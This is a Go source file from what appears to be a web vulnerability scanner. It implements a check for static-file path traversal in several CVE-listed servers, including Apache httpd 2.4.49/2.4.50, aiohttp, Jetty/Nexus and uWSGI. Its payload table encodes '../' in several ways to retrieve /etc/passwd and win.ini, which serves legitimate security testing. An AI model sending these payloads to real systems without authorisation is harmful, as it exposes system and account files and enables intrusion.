package web

import (
	"context"
	"net/http"
	"regexp"
	"slices"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(StaticTraversal{}) }

const ruleStaticTraversal = "http.static-traversal"

// staticClimbs are ways to write ../ that a static file handler may decode
// after checking the path, or not check at all: as written, encoded once
// (a slash, the dots, half the dots), encoded twice, and %%32%65 (Apache
// httpd 2.4.50's double decoding). {f} is the file, its slashes written the
// same way.
var staticClimbs = []struct{ name, up, slash, detour string }{
	{"plain", "../", "/", ""},
	// k climbs, a detour into a directory and out, then k+1 climbs (the
	// whole climb; up is empty): Node.js 8.5's path.normalize turns it into
	// an absolute path that a check for ".." passes (CVE-2017-14849).
	{"detour", "", "/", "../../../../yw/../../../../../"},
	{"encoded-slash", "..%2f", "%2f", ""},
	// Encoded slashes first, then the climb (Nexus Repository on Jetty,
	// CVE-2024-4956): the empty segments pass the check, the climb resolves
	// (no further than their number: as many as the climbs).
	{"encoded-slashes-first", "..%2F", "%2F", "%2F%2F%2F%2F%2F%2F%2F%2F"},
	{"encoded-dots", "%2e%2e/", "/", ""},
	{"half-encoded-dots", ".%2e/", "/", ""},
	{"double-encoded-slash", "..%252f", "%252f", ""},
	{"double-encoded-dots", "%%32%65%%32%65/", "/", ""},
	{"backslash", `..%5c`, `%5c`, ""},
}

// staticDefaults are directories servers commonly map to static files,
// tried after the site's own.
var staticDefaults = []string{"/static", "/public", "/assets"}

const (
	staticDepth       = 8
	maxStaticPrefixes = 4 // of the site's own directories, after the root
)

var staticPasswd = regexp.MustCompile(`root:[^:\r\n]*:0:0:`)

// StaticTraversal requests a file every system has (/etc/passwd, win.ini)
// through the root, Apache's stock aliases (on Apache httpd), up to four
// directories the site serves files from, and the usual static directories
// the server doesn't answer 404 for, climbing out with ../ written the ways a
// handler may decode after checking the path: as written, encoded once and
// twice, and Apache's %%32%65. The paths are sent as written. The file's
// content in the answer is the finding. This is the flaw of many static
// handlers' CVEs: Apache httpd 2.4.49 and 2.4.50 (CVE-2021-41773,
// CVE-2021-42013), aiohttp's follow_symlinks (CVE-2024-23334), uWSGI
// (CVE-2018-7490); see test/labs for which it finds.
type StaticTraversal struct{}

func (StaticTraversal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "http.static-traversal",
		Name: "Static file path traversal",
		Description: "Requests /etc/passwd and win.ini through each directory the site serves files from (and the usual " +
			"static ones), climbing out with ../ as written, encoded and double-encoded: the file served is the finding.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"traversal"},
		Rules:         []string{ruleStaticTraversal},
	}
}

// apacheAliases are Apache httpd's stock aliases, which map outside the
// document root's restrictions: 2.4.49 and 2.4.50 climb out of them
// (CVE-2021-41773, CVE-2021-42013), though they answer 404 themselves.
var apacheAliases = []string{"/cgi-bin", "/icons"}

// staticPrefixes are the directories to climb out of: the root; Apache's
// aliases where the server is Apache httpd; the site's own (from its
// files); and the usual static ones the server doesn't answer 404 for.
func staticPrefixes(ctx context.Context, env *engine.Env) []string {
	out := []string{""}
	if stack.Of(env).Shows(stack.Server, "apache") {
		out = append(out, apacheAliases...)
	}
	own := len(out)
	for _, c := range aliasCandidates(env) {
		if len(out) >= own+maxStaticPrefixes {
			break
		}
		if !slices.Contains(out, c[0]) {
			out = append(out, c[0])
		}
	}
	for _, d := range staticDefaults {
		if slices.Contains(out, d) {
			continue
		}
		ex, err := env.HTTP.Get(ctx, env.Target.Scheme+"://"+env.Target.Host+d+"/")
		if err != nil || ex.Response.StatusCode == http.StatusNotFound {
			continue
		}
		out = append(out, d)
	}
	return out
}

func (StaticTraversal) Run(ctx context.Context, env *engine.Env) error {
	for _, prefix := range staticPrefixes(ctx, env) {
		for _, c := range staticClimbs {
			if err := ctx.Err(); err != nil {
				return err
			}
			for _, t := range []struct {
				file string
				re   *regexp.Regexp
			}{{"etc" + c.slash + "passwd", staticPasswd}, {"windows" + c.slash + "win.ini", inject.WinINI}} {
				if t.re == inject.WinINI && c.name != "plain" && c.name != "encoded-slash" && c.name != "backslash" {
					continue // Windows: the forms its servers have shown
				}
				raw := prefix + "/" + c.detour + strings.Repeat(c.up, staticDepth) + t.file
				req, err := http.NewRequestWithContext(ctx, http.MethodGet, env.Target.Scheme+"://"+env.Target.Host+"/", nil)
				if err != nil {
					return nil
				}
				req.URL.Opaque = raw // sent as written
				ex, err := env.HTTP.Do(req)
				if err != nil {
					continue
				}
				m := t.re.Find(ex.Body)
				if m == nil {
					continue
				}
				ev := ex.Evidence()
				ev.Payload = raw
				ev.Highlight = strings.TrimSpace(string(m))
				ev.Data = map[string]string{"technique": c.name, "directory": prefix + "/"}
				env.Emit(finding.Finding{RuleID: ruleStaticTraversal, Confidence: finding.ConfidenceCertain,
					Location: finding.Location{URL: env.Target.Scheme + "://" + env.Target.Host + raw, Method: http.MethodGet},
					Evidence: ev})
				return nil
			}
		}
	}
	return nil
}
